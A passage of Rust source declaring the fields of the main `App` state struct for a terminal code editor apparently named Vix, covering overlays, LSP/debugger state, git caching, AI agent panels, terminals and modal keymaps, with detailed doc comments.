    pub(crate) qrcode: Option<String>,
    /// AI chat panel overlay (conversation with the configured assistant), when open.
    pub(crate) ai_panel: Option<crate::ai_panel::Panel>,
    /// Integrated terminals (PTY shells, T631): tabs, the active one, and
    /// whether the overlay is shown. Hidden terminals keep running.
    pub(crate) terminals: crate::terminal::Tabs<crate::terminal::Terminal>,
    /// AI diff-review overlay (accept/reject an Annotate/Improve transform), when open.
    ai_diff: Option<AiDiffState>,
    /// The edit plan of the coding agent's write the open `ai_diff` reviews
    /// (T923): the file and the text the proposal was made against.
    #[cfg(feature = "ai")]
    ai_diff_plan: Option<vix_edit_plan::EditPlan>,
    /// The running ACP coding agent (T635), when started.
    acp: Option<AcpHost>,
    /// The AI chat panel, set aside while an ACP prompt is open (T635).
    acp_parked_panel: Option<crate::ai_panel::Panel>,
    /// The active native provider conversation, shared by all front ends.
    #[cfg(feature = "ai-agents")]
    pub(crate) native_panel: Option<native_agents::NativePanel>,
    /// The last agent command and its session id, for **AI → Resume Agent**.
    acp_last_session: Option<(String, String)>,
    /// Files an ACP agent proposed a write to, each with the workspace root
    /// it was checked against (T857): a save of one re-checks containment.
    acp_written: std::collections::HashMap<PathBuf, PathBuf>,
    /// Receiver for the dashboard's background metric computations.
    dashboard_rx: Option<std::sync::mpsc::Receiver<DashMsg>>,
    /// Cancellation flag shared with the in-flight Workspace Dashboard workers
    /// so closing or reopening the dashboard stops previous directory walks.
    dashboard_cancel: Option<std::sync::Arc<std::sync::atomic::AtomicBool>>,
    /// Code outline overlay, when open.
    pub(crate) outline: Option<Outline>,
    /// Conflict overlay (T556, `git.conflict_list`): every merge conflict in
    /// the active buffer, when open.
    pub(crate) conflict_list: Option<crate::conflict_tool::List>,
    /// Persistent code-outline sidebar (symbol list following the cursor), when
    /// the dock is shown. Rebuilt by `refresh_outline_dock`.
    pub(crate) outline_dock: Option<Outline>,
    /// Cache key for the outline sidebar: `(active tab index, buffer revision)`,
    /// so symbols are rescanned only when the buffer changes.
    outline_dock_key: Option<(usize, u64)>,
    /// First-run welcome overlay, when shown.
    pub welcome: Option<WelcomePanel>,
    /// Markdown preview overlay, when open.
    pub(crate) markdown_preview: Option<MarkdownPreview>,
    /// The preview's table-of-contents jump list (T206), when open over it --
    /// built from `markdown_preview`'s own `toc`, so it only ever opens while
    /// the preview is also open.
    pub(crate) markdown_toc: Option<Outline>,
    /// Snippets picker overlay, when open.
    pub(crate) snippets: Option<crate::snippets::Picker>,
    /// The in-scope snippet library (bundled + global + media-type + project),
    /// rebuilt for the active buffer's media type.
    pub(crate) snippet_library: Vec<crate::snippets::Snippet>,
    /// The media-type key the `snippet_library` was last built for (cache guard).
    snippet_library_key: Option<String>,
    /// Active snippet tabstop session (Tab navigates the fields), when expanding.
    snippet_session: Option<SnippetSession>,
    /// The selection text captured for `PromptKind::SnippetPrefixFromSelection`
    /// (T205), waiting on the prefix prompt's answer.
    pending_snippet_body: Option<String>,
    /// Contact-browser overlay, when open.
    pub(crate) contacts: Option<ContactPanel>,
    /// Single-vCard view overlay, when open (above the contact browser).
    pub(crate) vcard: Option<VcardPanel>,
    /// LSP client: language-server process management and document sync.
    pub lsp: crate::lsp::Lsp,
    /// Last document revision pushed to a language server, keyed by file path, so
    /// edits sync once per change rather than once per frame.
    lsp_synced: std::collections::HashMap<PathBuf, u64>,
    /// The protocol position behind each row of the static results panel an
    /// LSP reply built (T795), parallel to its hits; `None` for a row that
    /// came from elsewhere (a task problem). Opening a row converts this
    /// position against the target buffer instead of trusting the row's
    /// column, which is only the raw protocol column plus one.
    lsp_row_origins: Vec<Option<lsp_dap::LspRowOrigin>>,
    /// Inline blame (T800e): where the cursor rests, the blame running on a
    /// worker, and the notes already found.
    #[cfg(feature = "git")]
    inline_blame: inline_blame::InlineBlame,
    /// Git commands that may fetch in a partial clone (T800f): the one
    /// running on a worker, and which repositories are partial clones.
    #[cfg(feature = "git")]
    git_fetch: git_fetch::GitFetch,
    /// What the status line last showed for the cursor's diagnostic (T614), so
    /// it updates only when the cursor's line or its diagnostic changes.
    diag_status: inline_diagnostics::DiagStatus,
    /// Debug Adapter Protocol client (one active session).
    pub(crate) dap: crate::dap::Dap,
    /// Breakpoints per file: absolute path → 1-based line → breakpoint
    /// (with its condition, hit condition and log message, T617).
    breakpoints: std::collections::HashMap<
        PathBuf,
        std::collections::BTreeMap<usize, crate::dap::SourceBreakpoint>,
    >,
    /// Where the debugger is currently stopped: `(path, 1-based line)`.
    dap_stopped: Option<(PathBuf, usize)>,
    /// The Debug panel: threads, stack, variable tree, watches (T617).
    pub(crate) dap_view: crate::dap::view::DebugView,
    /// The debugger prompts in progress (Edit Breakpoint, set variable).
    dap_edit: debug_panel::DebugEdit,
    /// Buffered output of the running test command, parsed on completion.
    test_buffer: Vec<String>,
    /// The Test panel's suite: the last run's outcome and cases, with any
    /// reruns folded in (T818); `None` before the first run.
    pub(crate) test_suite: Option<crate::test_runner::Suite>,
    /// The raw output the suite's `output_line`s index: the last full run's,
    /// with each rerun's appended.
    pub(crate) test_output: Vec<String>,
    /// How the running test command's results reach the panel.
    test_mode: test_panel::TestRunMode,
    /// Highlighted row in the test panel.
    pub(crate) test_selected: usize,
    /// LSP hover tooltip overlay, when shown.
    pub hover: Option<HoverPopup>,
    /// LSP completion overlay, when shown.
    pub(crate) completion: Option<CompletionPopup>,
    /// A debounced auto-completion request (T612): when to send it, and the
    /// trigger character that scheduled it (`None` for a word character).
    pub(crate) completion_due: Option<(std::time::Instant, Option<char>)>,
    /// Inline ghost-text completion state (T618).
    pub(crate) ghost: ghost::GhostState,
    /// When a debounced semantic-tokens request is due (T615).
    pub(crate) semantic_due: Option<std::time::Instant>,
    /// What the last semantic-tokens request was for (T615), so tokens are
    /// requested once per change or scrolled-to window, not every tick.
    pub(crate) semantic_requested: Option<semantic_tokens::SemanticKey>,
    /// Modal info dialog (Vix menu About / Website / Email), when open.
    pub dialog: Option<Dialog>,
    /// Color Converter dialog (Tools → Color Converter…), when open.
    pub(crate) color_converter: Option<crate::color_converter_tool::Converter>,
    /// Unit Converter dialog (Tools → Convert → Unit Converter…), when open.
    pub(crate) unit_converter: Option<crate::unit_converter_tool::Converter>,
    /// Calculator dialog (Tools → Calculator…), when open.
    pub(crate) calculator: Option<crate::calculator_tool::Calculator>,
    /// Regex tester dialog (Tools → Regex Tester…), when open.
    pub(crate) regex_tester: Option<crate::regex_tool::Tester>,
    /// Code-action chooser (LSP quick fixes / refactors), when open.
    pub(crate) code_actions: Option<CodeActionMenu>,
    /// A previewed code action's edit, waiting behind its diff tab to be
    /// applied or cancelled (T819).
    pub(crate) pending_preview: Option<workspace_edit::PendingPreview>,
    /// The files the last multi-file edit changed, with their state before
    /// it, for `lsp.revert_workspace_edit` (T819).
    last_workspace_edit: Option<Vec<workspace_edit::Changed>>,
    /// Code lenses per file (T726): server and local lenses, refresh
    /// debounce and pending resolves. See `app/code_lens.rs`.
    pub(crate) code_lenses: code_lens::LensMap,
    /// Document colors and links per file (T621). See `app/doc_links.rs`.
    pub(crate) doc_extras: doc_links::DocExtrasMap,
    /// Pomodoro timer state (Tools → Pomodoro…). Stays `Some` and keeps counting
    /// down even after the dialog is closed via Start; see [`Visible::POMODORO`].
    pub(crate) pomodoro: Option<crate::pomodoro_tool::Timer>,
    /// Wall-clock anchor for the running Pomodoro countdown; `None` while idle.
    pomodoro_last_tick: Option<std::time::Instant>,
    /// Last-seen on-disk modification time per open file path, for detecting
    /// external changes (auto-reload). Seeded lazily on first poll.
    disk_mtimes: std::collections::HashMap<PathBuf, std::time::SystemTime>,
    /// Last-seen mtime of the workspace manifests language servers watch
    /// (`Cargo.toml`, `package.json`, …) whether or not they are open (T623).
    manifest_mtimes: std::collections::HashMap<PathBuf, Option<std::time::SystemTime>>,
    /// A file operation waiting for language servers' `will*Files` edits (T623).
    pending_file_op: Option<lsp_file_ops::PendingFileOp>,
    /// The recursive file-watcher scan's state (T623).
    watch_scan: lsp_file_ops::WatchState,
    /// The open remote workspace and any background connect (T713, T714).
    pub(crate) remote: remote_session::RemoteState,
    /// Throttle anchor for the external-change poll; `None` until the first poll.
    last_disk_poll: Option<std::time::Instant>,
    /// When format-on-save triggered an async LSP format, the path to re-save once
    /// the formatting edits land.
    format_save_pending: Option<PathBuf>,
    /// Throttle anchor for interval auto-save; `None` until the first tick.
    last_auto_save: Option<std::time::Instant>,
    /// Bumped by background answers the frame stamp cannot see otherwise
    /// ([`App::request_frame`], T893).
    frame_requests: u64,
    /// `(tab, revision, cursor, top line, rows)` the word-occurrence
    /// highlight was last built for: the marks depend on the viewport too
    /// (T852), so scrolling rebuilds them.
    word_highlight_key: Option<(usize, u64, usize, usize, usize)>,
    /// `(active tab, revision)` the backlinks dock was last built for.
    backlinks_follow_key: Option<(usize, u64)>,
    /// `(active tab, revision)` the misspelling underlines were last built for
    /// (T597), so a redraw with nothing edited does not re-scan the buffer.
    spell_key: Option<(usize, u64)>,
    /// `(active tab, revision)` the coverage gutter was last built for (T597).
    coverage_key: Option<(usize, u64)>,
    /// Explorer clipboard: paths plus whether this is a cut (move) or copy.
    pub(crate) clip: Vec<PathBuf>,
    /// Position-history jump list (Alt+Left / Alt+Right).
    pub(crate) nav_history: Vec<Location>,
    /// User bookmarks (file + line, and a mnemonic when one was given,
    /// T936), toggled per line and navigable as a set.
    pub(crate) bookmarks: Vec<bookmarks::Bookmark>,
    /// The workspace key whose saved bookmarks were read back this run
    /// (T936), so saving the session never wipes bookmarks it did not load.
    pub(crate) bookmarks_loaded_for: Option<String>,
    /// This workspace's changelists (T941): named groups of changed files
    /// in the Git changes panel, saved beside the session.
    pub(crate) changelists: crate::git::Changelists,
    /// The workspace key whose saved changelists [`App::changelists`] holds.
    #[cfg(feature = "git")]
    pub(crate) changelists_loaded_for: Option<String>,
    /// The file the new-changelist prompt moves into the list it makes.
    #[cfg(feature = "git")]
    pub(crate) changelist_new_moves: Option<String>,
    /// Current index into [`App::nav_history`].
    pub(crate) nav_idx: usize,
    /// Terminal image picker; `None` until set from a real terminal (so tests
    /// and headless use construct fine), and on terminals without graphics.
    pub picker: Option<ImagePicker>,
    /// How to ask the terminal for its graphics support, installed by the
    /// terminal front end and run once, the first time an image is opened
    /// (T749). Probing at startup instead cost every launch a round trip of
    /// terminal queries — and ~250 ms on a terminal that never answers them
    /// — although most sessions never show an image. `None` (tests, the GUI
    /// front ends) leaves [`App::picker`] as it is.
    pub image_probe: Option<fn() -> Option<ImagePicker>>,
    /// Persisted user settings.
    pub settings: Settings,
    /// Settings file this app persists to. `None` — the normal case — uses the
    /// user's config directory; set via [`App::with_settings_path`] to keep a
    /// run's settings out of it (tests, embedders).
    pub(crate) settings_path: Option<PathBuf>,
    /// Session file this app persists to (open files, script trust, …).
    /// `None` — the normal case — uses the user's config directory; set via
    /// [`App::with_session_path`] to keep a run's session out of it (tests,
    /// embedders) — same shape as [`App::settings_path`].
    pub(crate) session_path: Option<PathBuf>,
    /// The program a new integrated terminal runs in place of `$SHELL`
    /// (T934). `None`, as always outside tests, runs the user's shell; the
    /// integration tests set `/bin/sh`, so no terminal test runs the
    /// developer's own shell and its start-up files.
    #[cfg_attr(
        all(not(feature = "terminal"), not(test)),
        expect(dead_code, reason = "only the integrated terminal reads it")
    )]
    pub(crate) terminal_shell: Option<String>,
    /// Which pane has focus.
    pub focus: Focus,
    /// Which UI surfaces are currently shown (T149 — see [`Visible`]).
    pub(crate) visible: Visible,
    /// The last 14 single-purpose, mutually-independent toggles (T149 —
    /// see [`AppFlags`]).
    pub flags: AppFlags,
    /// Whether a keyboard macro is being recorded or replayed right now
    /// (T149 — recording and playing are mutually exclusive: `play_macro`
    /// refuses to start while recording, so an enum replaces what were two
    /// separate bools).
    pub(crate) macro_state: MacroState,
    /// The recorded editor key sequence, replayed by `macro.play`.
    macro_keys: Vec<KeyEvent>,
    /// In-progress word-completion cycle (buffer-word autocomplete).
    complete_session: Option<CompleteSession>,
    /// Cursor position captured when an LSP rename prompt was opened, used to
    /// send the rename request on submit: `(file, 0-based line, character)`.
    rename_at: Option<(PathBuf, u32, u32)>,
    /// Selection captured when the "Edit selection with instruction" prompt
    /// was opened (T125), used to run the AI edit on submit: the tab and the
    /// exact range to replace.
    #[cfg(feature = "ai")]
    ai_instruction_target: Option<(usize, AiTarget)>,
    /// The last Org link stored with **Org → Hyperlinks → Store Link** (seeds
    /// the Insert Link… prompt).
    stored_org_link: Option<String>,
    /// Org agenda restriction lock (**Org → Agenda → Set Restriction Lock**):
    /// when set, agenda views scan only this file. Session-only, like Emacs's
    /// `C-c C-x <`.
    agenda_restriction: Option<PathBuf>,
    /// In-progress dedicated source-block edit (Org `C-c '`), if any.
    src_edit: Option<SrcEdit>,
    /// The notebook view (T804): open over an `.ipynb` buffer, or hidden
    /// while one of its cells is edited in a tab.
    pub(crate) notebook: Option<notebook::View>,
    /// The notebook cell being edited in a tab of its own, if any.
    notebook_cell: Option<notebook::CellEdit>,
    /// Org table rectangle clipboard (`C-c C-x M-w`/`C-w`/`C-y`), separate from
    /// the normal text clipboard, matching Emacs's own dedicated table
    /// rectangle clipboard. Row-major cell text.
    table_rectangle_clip: Option<Vec<Vec<String>>>,
    /// The link target entered in the first Insert Link… prompt, held while the
    /// description prompt is open.
    pending_link_target: Option<String>,
    /// Direction of a pending `selectionRange` request (`true` = expand, `false`
    /// = shrink), applied when the response arrives.
    expand_selection_dir: Option<bool>,
    /// Linked-editing ranges (char offsets in the active buffer) captured when
    /// the linked-edit prompt was opened, replaced together on submit.
    linked_ranges: Option<Vec<(usize, usize)>>,
    /// Cached current git branch (or short hash when detached), when in a repo.
    pub(crate) git_branch: Option<String>,
    /// Cached `git status` rows (changed files), refreshed on save / git actions.
    pub(crate) git_status: Vec<crate::git::FileStatus>,
    /// Cached HEAD blob text per file path, for the editor diff gutter. Cleared
    /// on save / git actions so it refetches.
    #[cfg(feature = "git")]
    git_head_cache: std::collections::HashMap<PathBuf, String>,
    /// The `(path, buffer revision)` the diff gutter was last computed for
    /// (T510: `refresh_git_gutter` is called every redraw, so this skips
    /// recomputing the Myers diff when neither has changed since).
    #[cfg(feature = "git")]
    git_gutter_cache_key: Option<(PathBuf, u64, String)>,
    /// Cached text of each file at the chosen gutter base (T664), for bases
    /// other than HEAD. Cleared with `git_head_cache` and on a base change.
    #[cfg(feature = "git")]
    git_gutter_base_cache: std::collections::HashMap<PathBuf, String>,
    /// The branch review shown in the editor (T665: **Git -> Review Range**).
    #[cfg(feature = "git")]
    pub review: Option<git_review::ReviewState>,
    /// What the scans behind [`App::sticky_header`] and [`App::breadcrumb`]
    /// learned (T511, T858): each reads up from its own line to the nearest
    /// declaration, never the whole buffer, and keeps what it saw across an
    /// edit for the lines above it. `RefCell` because both callers only have
    /// `&App` — sticky-scroll and the breadcrumb bar are read-only rendering
    /// queries, not state mutations.
    sticky_scan: std::cell::RefCell<Option<enclosing_symbol::SymbolScan>>,
    /// The breadcrumb's half of [`App::sticky_scan`].
    crumb_scan: std::cell::RefCell<Option<enclosing_symbol::SymbolScan>>,
    /// Parsed coverage report (T210: **Tools → Load Coverage File…**), if one
    /// has been loaded. Stays cached across a Toggle Coverage Gutter off/on.
    coverage: Option<vix_coverage::Report>,
    /// Loaded spell checker for the active locale, when spell-checking is on and
    /// a dictionary was found.
    pub(crate) speller: Option<crate::spellcheck::SpellChecker>,
    /// Locale the loaded (or last-attempted) [`speller`](Self::speller) is for, so
    /// it is reloaded only on a locale change.
    speller_locale: Option<String>,
    /// Why [`speller`](Self::speller) is `None`, when spell-checking is on and
    /// loading genuinely failed for `speller_locale` (a permission error, a
    /// corrupt dictionary, or no dictionary for that locale) rather than
    /// simply never having been attempted. `vix_spellcheck::Error`
    /// distinguishes all three (T541, Run H: `ensure_speller` used to
    /// discard which one via `.ok()`, going "silently inert" exactly as its
    /// own doc comment admitted, with that admission never reaching the
    /// user); this is the formatted detail `open_spell_suggest` surfaces.
    speller_error: Option<String>,
    /// Saved dock/status visibility while zen (focus) mode is active, restored on
    /// exit. `Some` iff zen mode is on. Holds (explorer, messages, bottom, status).
    pub(crate) zen_saved: Option<(bool, bool, bool, bool)>,
    /// Bottom-dock line buffer.
    pub bottom_dock: crate::bottom_dock::BottomDock,
    /// Horizontal scroll offset (chars) of the bottom dock.
    pub(crate) bottom_hscroll: usize,
    /// Horizontal scroll offset (chars) of the file explorer.
    pub(crate) explorer_hscroll: usize,
    /// Horizontal scroll offset (chars) of the message drawer.
    pub(crate) messages_hscroll: usize,
    /// Month navigation state for the calendar box.
    pub(crate) calendar: crate::calendar::Calendar,
    /// Row-selection state for the clock box.
    pub(crate) clock: crate::clock::Clock,
    /// Keyboard-shortcut overlay (Help → Keyboard Shortcuts…, F1), when open:
    /// a filterable, header-sortable action/shortcut table.
    pub(crate) help: Option<crate::keyboard_shortcut_panel::Panel>,
    /// Keybinding editor overlay (Vix → Keybindings…), when open: a
    /// filterable, header-sortable, *selectable* action/shortcut table
    /// (T204) that also supports rebind and reset, unlike the read-only
    /// [`App::help`] panel it's a sibling of.
    pub(crate) keybinding_editor: Option<vix_keybinding_editor_panel::Panel>,
    /// The `action_id` a `PromptKind::RebindKey` prompt (opened from the
    /// keybinding editor) is currently rebinding, stashed while the prompt
    /// is open — mirrors [`PendingScriptPrompt`]'s "extra context lives in
    /// its own field" convention (`PromptKind` variants carry none).
    pending_rebind_action_id: Option<String>,
    /// Status-bar text.
    pub status: String,
    /// The status text screen-reader mode last copied into the Messages
    /// dock (`App::keep_status_message`), so each message is kept once.
    kept_status: String,
    /// Pane rectangles recorded during the last render.
    pub layout: Layout,
    /// What the terminal can show (T628): the color depth every frame is
    /// downsampled to, and whether URLs get OSC 8 hyperlinks. The terminal
    /// front end sets it from the environment at startup.
    pub terminal_caps: crate::term_caps::TerminalCaps,
    /// File paths under the workspace root, for the palette file finder.
    file_index: Vec<PathBuf>,
    /// Whether `file_index` is complete, still building, or cut short (T845).
    pub(crate) file_index_state: file_index::FileIndexState,
    /// The workspace folders `file_index` was walked from.
    file_index_folders: Vec<PathBuf>,
    /// The background walk finishing `file_index`, while one runs (T845).
    file_index_job: Option<file_index::FileIndexJob>,
    /// Files the last in-process scan read and found no candidate line in,
    /// so a narrower scan can skip them while unchanged (T830).
    scan_memo: std::sync::Arc<std::sync::Mutex<remote_search::ScanMemo>>,
    /// The workspace search scanning in the background, while one runs
    /// (T869).
    workspace_search_job: Option<workspace_search_job::SearchJob>,
    /// The generation the next workspace search request takes (T869).
    workspace_search_generation: u64,
    /// How long the last completed background workspace search took (T869).
    workspace_search_timing: Option<workspace_search_job::SearchTiming>,
    /// The git refresh running in the background: the first one (T830), or
    /// one a save, rename or finished command asked for (T800a).
    git_refresh_job: Option<git_refresh::GitRefreshJob>,
    /// A background git refresh was asked for and has not started yet
    /// (T800a): the next [`App::tick`] starts it once none is in flight, so
    /// a burst of requests (Save All, a rebase's commands) costs one run.
    git_refresh_wanted: bool,
    /// How long a whole-repository `git status` may take before the
    /// file-system monitor hint is posted (T800h); only tests change it.
    #[cfg_attr(
        not(feature = "git"),
        allow(dead_code, reason = "only the git capability runs git status")
    )]
    git_slow_status: std::time::Duration,
    /// The repositories (by `git rev-parse --show-toplevel`) already given
    /// the file-system monitor hint this session (T800h).
    #[cfg_attr(
        not(feature = "git"),
        allow(dead_code, reason = "only the git capability runs git status")
    )]
    git_fsmonitor_hinted: std::collections::HashSet<String>,
    /// The file sizes past which opening warns or goes to the Large File
    /// Viewer (T830); only tests change them.
    open_thresholds: crate::large_file::Thresholds,
    /// Cursor offset captured when the palette opened, so the `:` go-to-line
    /// preview can revert on cancel and the jump records the true origin.
    palette_origin: Option<usize>,
    /// When set (by `project.subproject.find_file`), restricts the palette's
    /// Files mode to entries under this project-relative directory instead
    /// of the whole workspace. Cleared whenever the palette closes.
    palette_file_scope: Option<String>,
    /// When set, the palette's Files mode lists these paths instead of the
    /// project index (a Cowork guest browsing the host's shared files,
    /// T696). Cleared whenever the palette closes.
    palette_files_override: Option<Vec<PathBuf>>,
    /// The palette's accepted-query history, recalled with `Up`/`Down` (T630).
    pub(crate) palette_history: palette::QueryHistory,
    /// How each picker was last left, for `palette.resume` (T630).
    pub(crate) picker_memory: command_palette::PickerMemory,
    /// The last picker preview built, keyed by its source and line, so a
    /// redraw of the same highlight reads nothing (T630).
    picker_preview_cache: Option<command_palette::PreviewCache>,
    /// In-memory cache of resolved/edited lifecycle commands for the current
    /// workspace root (`project.*`/`project.subproject.*` actions) — the
    /// highest-precedence layer in `crate::tasks::lifecycle::
    /// effective_lifecycle`. Lazily loaded from the session store by
    /// [`App::ensure_project_session_loaded`].
    project_command_cache: crate::tasks::lifecycle::LifecycleCommands,
    /// Per-slot command run history for the current workspace root, paired
    /// with `project_command_cache`.
    project_history: ProjectHistory,
    /// The most recently run project command of any kind (a lifecycle
    /// command or a named task), for `project.repeat_last_task`.
    project_last_command: Option<String>,
    /// Where and with which problem matcher `project_last_command` ran
    /// (T817), so Repeat Last Task runs it the same way. Not persisted: a
    /// command restored from the session store runs at the workspace root
    /// with `auto`.
    project_last_run: Option<LastProjectRun>,
    /// Context for a pending [`PromptKind::ProjectCommand`] prompt.
    pending_project_command: Option<PendingProjectCommand>,
    /// The CMake status-bar segment (T799), recomputed when the CMake
    /// settings change; empty outside a CMake project.
    cmake_segment: String,
    /// A `project.cmake.debug` launch waiting for its build to succeed.
    cmake_debug_after_build: Option<cmake::CmakeDebugLaunch>,
    /// A debug target or Debug lens launch waiting for its prerequisite to
    /// succeed (T821).
    debug_launch_pending: Option<debug_target::PendingDebugLaunch>,
    /// The debug target started last in this run of Vix, which **Start or
    /// Continue** starts again (T821).
    last_debug_target: Option<String>,
    /// Action ids of commands recently run from the palette, most-recent first
    /// (capped). Surfaced at the top of the `>` command list when the query is
    /// empty, and used as a tiebreak when ranking matches.
    command_recents: Vec<String>,
    /// The most recent search pattern (regex), so Find Next / Find Previous can
    /// repeat it after the find box has closed.
    last_search: Option<String>,
    /// Stack of recently closed file paths, most-recent last, for Reopen Closed
    /// Tab (`Ctrl+Shift+T`). Capped to a small number.
    closed_tabs: Vec<PathBuf>,
    /// The command currently streaming into the bottom dock, if any.
    running_command: Option<RunningCommand>,
    /// The open side-by-side comparison, if any (T660).
    compare: Option<compare::CompareState>,
    /// A background AI transform whose result will replace editor text, if any.
    ai_replace: Option<AiReplace>,
    /// Handle to the latest spawned AI CLI child process so `App::on_exit` can
    /// terminate it cleanly instead of orphaning it on quit.
    #[cfg(feature = "ai")]
    ai_cli_child: Option<std::sync::Arc<std::sync::Mutex<std::process::Child>>>,
    /// The latest AI CLI's prompt file, owned by its reader thread (which
    /// deletes it when the CLI exits); `App::on_exit` deletes one still in use.
    #[cfg(feature = "ai")]
    ai_cli_temp: std::sync::Weak<crate::fileops::PrivateTempFile>,
    /// The theme name currently applied as a menu hover/keyboard preview (reverted
    /// to the committed theme when the menu closes or the pointer leaves it).
    theme_preview: Option<String>,
    /// Which view's horizontal scrollbar is being dragged, if any.
    hbar_active: Option<HBar>,
    /// Max horizontal scroll (`content_width − viewport`) recorded each render for
    /// the editor, explorer, message drawer, and bottom dock, for scrollbar drag.
    pub(crate) editor_hmax: usize,
    /// See [`Self::editor_hmax`].
    pub(crate) explorer_hmax: usize,
    /// See [`Self::editor_hmax`].
    pub(crate) messages_hmax: usize,
    /// See [`Self::editor_hmax`].
    pub(crate) bottom_hmax: usize,
    /// Which dock (if any) is being resized by an in-progress edge drag.
    dock_resize: Option<DockResize>,
    /// Which Emacs chord prefix is pending, if any (T149 — see [`EmacsChord`]).
    emacs_chord: EmacsChord,
    /// The pending chord context of a table-driven keymap (ttt's `"C-k"` or
    /// `"C-l"`), set by its prefix key and consumed by the next key.
    table_chord: Option<&'static str>,
    /// The interactive Org agenda view backing the current agenda buffer, if one
    /// is open — maps buffer lines to source tasks so `t` can toggle them.
    agenda: Option<AgendaView>,
    /// Vim keymap: the in-progress `:` command-line text, when the command line
    /// is open.
    vim_cmd: Option<String>,
    /// Vim keymap: the first key of a pending two-key Normal-mode operator
    /// (`g`, `d`, or `y`), awaiting its second key.
    vim_pending: Option<char>,
    /// Spacemacs keymap: the in-progress `Space` leader key sequence (after `SPC`
    /// in Normal mode), or `None` when no leader is pending.
    spacemacs_leader: Option<String>,
    /// The active interactive-tutorial session, if `vix --tutor` or **Help →
    /// Tutorial** has opened one this run (`crates/vix-tutor/spec/index.md`).
    tutor: Option<tutor::TutorSession>,
    /// Vi/Spacemacs keymaps, when `Settings::modal_engine` is on: the current
    /// mode (`crates/vix-modal/spec/index.md`). Meaningless and unread when
    /// the setting is off — `modal_insert` alone still drives Insert-mode
    /// text passthrough either way, so this field only tracks Visual /
    /// Visual Line on top of that (T112; T113+ migrate more onto it).
    modal_mode: vix_modal::Mode,
    /// The modal engine's in-progress numeric count prefix (`3` before a
    /// motion). Reset after every motion fires or a pending key resolves.
    modal_count: vix_modal::Count,
    /// The modal engine's `gg` (T149: [`ModalPending::G`]) / `"` register-select
    /// (T149: [`ModalPending::RegisterSelect`]) pending sub-state, if any
    /// (T113/T114). Distinct from the old table's own `vim_pending`, which
    /// still owns `d`/`y`'s pending second key when `Settings::modal_engine`
    /// is off — once it's on, `d`/`c`/`y` are the modal engine's own (T114;
    /// `modal_pending_operator` below), and `vim_pending`'s `d`/`y` arms
    /// never run.
    modal_pending: ModalPending,
    /// The modal engine is waiting for the target character of a pending
    /// `f`/`t`/`F`/`T` (T113), holding that key itself so the handler knows
    /// which of the four to run once the target arrives.
    modal_pending_find: Option<char>,
    /// Vi/Spacemacs (T846): where the cursor was when `/` opened the find
    /// bar, so `<CR>` lands on the first match after it, as Vim's search
    /// does, whatever the bar's live preview moved through while typing.
    vi_search_origin: Option<usize>,
    /// An operator (`d`/`c`/`y`, T114) waiting for its motion, text object,
    /// or a doubled repeat of itself (`dd`/`cc`/`yy` — the whole current
    /// line). Any of `modal_pending`/`modal_pending_find` above can still
    /// be reached while this is set (`d3fx`, `dgg`, …) — they resolve to a
    /// motion the same way either way, per
    /// [`App::apply_modal_motion_fallible`].
    modal_pending_operator: Option<char>,
    /// The numeric count that was in progress when `modal_pending_operator`
    /// was set (`2` in `2dw`), captured so the motion typed after the
    /// operator can accumulate its own, separate count (`2d3w`) — the two
    /// multiply per the spec's own `{count1}{operator}{count2}{motion}`
    /// rule. `1` (not `modal_count`'s own "no digits yet" `None` state) when
    /// no operator is pending, so it's always safe to multiply into a
    /// motion's count unconditionally.
    modal_operator_count: usize,
    /// The register `"{letter}` selected for the *next* operator or
    /// `p`/`P` (T114), consumed and cleared the moment that command runs.
    /// `None` means the unnamed register — real `vix_clipboard`, which
    /// every other keymap's Cut/Copy/Paste also reads and writes, so `""`
    /// stays exactly as interoperable as before the engine existed.
    modal_active_register: Option<char>,
    /// The named `a`-`z` registers (T114, § Design: registers) — session-only,
    /// never persisted, by design.
    modal_registers: vix_modal::register::Registers,
    /// Whether the unnamed register's last write was line-wise or
    /// character-wise (T114). `vix_clipboard` only stores text, not this
    /// classification, so the modal engine tracks it here for `p`/`P` to
    /// read back — meaningless (and never read) whenever the *named*
    /// register was used instead, which carries its own
    /// [`vix_modal::register::RegisterKind`].
    modal_unnamed_kind: vix_modal::register::RegisterKind,
    /// The unnamed register's text when it was last written from a buffer
    /// that lives in memory only (T805: a sensitive result), kept here
    /// instead of on the system clipboard, beside what the clipboard held at
    /// that moment. `p` reads it while the clipboard is unchanged; a newer
    /// copy anywhere replaces it.
    modal_private_unnamed: Option<(String, Option<String>)>,
    /// The Vi keymap's preferred display column for `j`/`k` (T838, Vim's
    /// `curswant`): `(column, cursor, buffer length)` as the last vertical
    /// motion or `$` left them; used only while the cursor and the length
    /// still match, so any other motion or edit starts afresh.
    modal_curswant: Option<(usize, usize, usize)>,
    /// The modal engine is waiting for the object-selector second key of a
    /// pending `i`/`a` (T115), holding which of the two it was.
    modal_pending_text_object: Option<char>,
    /// Dot-repeat (T115): the raw keys of the command currently in
    /// progress, rebuilt from scratch every time the engine is in a neutral
    /// (nothing pending) state — see `src/app/modal.rs`'s own doc comment
    /// on `App::modal_normal_key` for the exact rule. Not itself what `.`
    /// replays; [`App::modal_last_change`] is.
    modal_recording: Vec<KeyEvent>,
    /// Dot-repeat (T115): the raw Normal-mode keys of the last command that
    /// actually changed the buffer (`d{motion}`, a text object, `p`/`P`, or
    /// the command that opened an Insert session, T837) —
    /// exactly what `.` replays, `{count}.` overriding its recorded count.
    /// Empty until the first such change happens.
    modal_last_change: Vec<KeyEvent>,
    /// Dot-repeat (T837): the Insert-mode keys of the last change, when it
    /// went on into Insert mode (`ciw`, `cw`, `i`, `o`, …) — the text,
    /// backspaces and line breaks typed there, ending with the `Esc` that
    /// left it. Replayed after [`App::modal_last_change`] only if that put
    /// the editor back in Insert mode; empty for a change without one.
    modal_last_change_insert: Vec<KeyEvent>,
    /// The undo state (`History::current`) when [`App::modal_recording`]
    /// last started afresh (T837): where the change in progress began, so
    /// leaving Insert mode can fold everything since into one undo step.
    modal_recording_seq: Option<usize>,
    /// The Insert-mode session being recorded as part of a change (T837),
    /// from the key that entered Insert mode to the `Esc` that leaves it.
    modal_insert_record: Option<modal::InsertRecord>,
    /// The exact half-open range a Visual-mode text object (`viw`, `va(`)
    /// last selected (T840). While the selection still equals it, a Visual
    /// operator acts on exactly that range; any other selection follows
    /// Vim's inclusive rule (`vix_modal::operator::visual_range`).
    modal_visual_exact: Option<(usize, usize)>,
    /// The Helix keymap's `.` state: the last change and the Insert-mode
    /// session `c`/`i`/`a` opened (`tui/src/app/helix.rs`).
    helix: helix::HelixState,
}

impl App {
    /// Build the editor, welcome messages, and LSP client for a fresh app, and
